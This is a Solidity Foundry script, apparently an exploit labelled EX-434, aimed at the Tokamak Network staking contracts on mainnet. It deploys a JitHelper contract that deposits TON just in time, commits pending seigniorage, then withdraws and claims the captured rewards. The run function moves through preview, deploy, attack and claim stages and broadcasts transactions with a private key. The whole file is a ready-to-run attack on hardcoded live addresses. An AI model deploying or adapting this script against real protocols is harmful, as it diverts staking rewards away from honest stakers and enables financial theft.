// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function envString(string calldata) external view returns (string memory);
    function envOr(string calldata, string calldata) external view returns (string memory);
    function envOr(string calldata, uint256) external view returns (uint256);
    function envOr(string calldata, address) external view returns (address);
    function envUint(string calldata) external view returns (uint256);
    function addr(uint256) external view returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function transfer(address,uint256) external returns (bool);
    function transferFrom(address,address,uint256) external returns (bool);
}
interface IWTON is IERC20 {
    function swapFromTON(uint256) external returns (bool);
}
interface IDepositManager {
    function deposit(address layer2, uint256 amount) external returns (bool);
    function requestWithdrawal(address layer2, uint256 amount) external returns (bool);
    function processRequests(address layer2, uint256 n, bool receiveTON) external returns (bool);
    function numPendingRequests(address layer2, address account) external view returns (uint256);
    function getDelayBlocks(address layer2) external view returns (uint256);
}
interface ICoinage is IERC20 { function factor() external view returns (uint256); }
interface ISeigManager {
    function lastSeigBlock() external view returns (uint256);
    function lastCommitBlock(address) external view returns (uint256);
    function paused() external view returns (bool);
    function coinages(address) external view returns (address);
    function commissionRates(address) external view returns (uint256);
    function minimumAmount() external view returns (uint256);
    function isCommissionRateNegative(address) external view returns (bool);
}
interface ICandidate {
    function updateSeigniorage() external returns (bool);
    function operator() external view returns (address);
}

/// @notice Atomic depositor/committer/withdrawer. Deployed by the broadcaster; only the
/// broadcaster (msg.sender at attack time) can pull TON and receive the claim.
contract JitHelper {
    address public constant TON = 0x2be5e8c109e2197D077D13A82dAead6a9b3433C5;
    address public constant WTON = 0xc4A11aaf6ea915Ed7Ac194161d2fC9384F15bff2;
    address public constant DM = 0x0b58ca72b12F01FC05F8f252e226f3E2089BD00E;
    address public constant SM = 0x0b55a0f463b6DEFb81c6063973763951712D0E5F;
    address public immutable layer2;
    uint256 public lastCoinBalance;
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    constructor(address _layer2) {
        layer2 = _layer2;
        IERC20(TON).approve(WTON, type(uint256).max);
        IERC20(WTON).approve(DM, type(uint256).max);
    }
    function attack(uint256 tonAmount) external {
        require(IERC20(TON).transferFrom(msg.sender, address(this), tonAmount), "pull TON");
        require(IWTON(WTON).swapFromTON(tonAmount), "wrap");
        require(IDepositManager(DM).deposit(layer2, tonAmount * 1e9), "deposit");
        require(ICandidate(layer2).updateSeigniorage(), "updateSeigniorage");
        address coinage = ISeigManager(SM).coinages(layer2);
        uint256 bal = ICoinage(coinage).balanceOf(address(this));
        lastCoinBalance = bal;
        emit log_named_uint("coinage_balance_after_commit_wton", bal);
        require(IDepositManager(DM).requestWithdrawal(layer2, bal), "requestWithdrawal");
    }
    function claim() external returns (uint256 out) {
        uint256 n = IDepositManager(DM).numPendingRequests(layer2, address(this));
        require(n > 0, "no pending request");
        require(IDepositManager(DM).processRequests(layer2, n, true), "processRequests");
        out = IERC20(TON).balanceOf(address(this));
        require(IERC20(TON).transfer(msg.sender, out), "send TON");
        emit log_named_uint("claimed_ton", out);
    }
}

/// @title Tokamak JIT seigniorage capture execution script (EX-434)
contract TokamakJit {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant TON = 0x2be5e8c109e2197D077D13A82dAead6a9b3433C5;
    address constant WTON = 0xc4A11aaf6ea915Ed7Ac194161d2fC9384F15bff2;
    address constant DM = 0x0b58ca72b12F01FC05F8f252e226f3E2089BD00E;
    address constant SM = 0x0b55a0f463b6DEFb81c6063973763951712D0E5F;
    address constant TOT = 0x47e264ea9b229368aa90c331D3f4CBe0b4c0f01d;
    address constant DEFAULT_L2 = 0xf3B17FDB808c7d0Df9ACd24dA34700ce069007DF;
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    function _log(string memory k, uint256 v) internal { emit log_named_uint(k, v); }

    function run() external {
        string memory stage = vm.envOr("STAGE", string("preview"));
        address layer2 = vm.envOr("LAYER2", DEFAULT_L2);
        uint256 amount = vm.envOr("TON_AMOUNT_WEI", uint256(2500 * 1e18));
        address coinage = ISeigManager(SM).coinages(layer2);
        uint256 supply = ICoinage(coinage).totalSupply();
        uint256 totBal = IERC20(TOT).balanceOf(layer2);
        uint256 lastSeig = ISeigManager(SM).lastSeigBlock();
        uint256 comm = ISeigManager(SM).commissionRates(layer2);
        address operator = ICandidate(layer2).operator();
        uint256 opBal = ICoinage(coinage).balanceOf(operator);

        _log("chain_id", block.chainid);
        _log("block", block.number);
        _log("timestamp", block.timestamp);
        _log("layer2", uint256(uint160(layer2)));
        _log("coinage", uint256(uint160(coinage)));
        _log("lastSeigBlock", lastSeig);
        _log("lastCommitBlock", ISeigManager(SM).lastCommitBlock(layer2));
        _log("paused", ISeigManager(SM).paused() ? 1 : 0);
        _log("coinage_totalSupply_raw", supply);
        _log("tot_balance_layer2_raw", totBal);
        _log("uncommitted_raw", totBal > supply ? totBal - supply : 0);
        _log("commission_rate_ray", comm);
        _log("minimumAmount_raw", ISeigManager(SM).minimumAmount());
        _log("operator_coinage_balance_raw", opBal);
        _log("withdrawal_delay_blocks", IDepositManager(DM).getDelayBlocks(layer2));
        _log("proposed_ton_amount_wei", amount);
        // projection uses current uncommitted U only (understates by new seig accrued at commit)
        uint256 proj = amount * (totBal > supply ? totBal - supply : 0) / (supply + amount) * (1e27 - comm) / 1e27;
        _log("projected_profit_wton_understated_raw", proj);

        if (_eq(stage, "preview")) return;
        require(_eq(vm.envOr("CONFIRM_BROADCAST", string("NO")), "YES"), "Set CONFIRM_BROADCAST=YES");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        if (_eq(stage, "deploy")) {
            vm.startBroadcast(pk);
            JitHelper h = new JitHelper(layer2);
            vm.stopBroadcast();
            emit log_named_address("helper_address", address(h));
        } else if (_eq(stage, "attack")) {
            address helper = vm.envOr("HELPER", address(0));
            require(helper != address(0), "Set HELPER to deployed JitHelper address");
            require(opBal >= ISeigManager(SM).minimumAmount(), "operator collateral below minimum; use sibling with sufficient operator stake or top up operator first");
            require(totBal > supply, "no uncommitted seigniorage for this layer");
            require(block.number > lastSeig, "lastSeigBlock not past");
            vm.startBroadcast(pk);
            IERC20(TON).approve(helper, amount);
            JitHelper(helper).attack(amount);
            vm.stopBroadcast();
        } else if (_eq(stage, "claim")) {
            address helper = vm.envOr("HELPER", address(0));
            require(helper != address(0), "Set HELPER to deployed JitHelper address");
            vm.startBroadcast(pk);
            JitHelper(helper).claim();
            vm.stopBroadcast();
        } else {
            revert("STAGE must be preview|deploy|attack|claim");
        }
    }
    function _eq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }
}
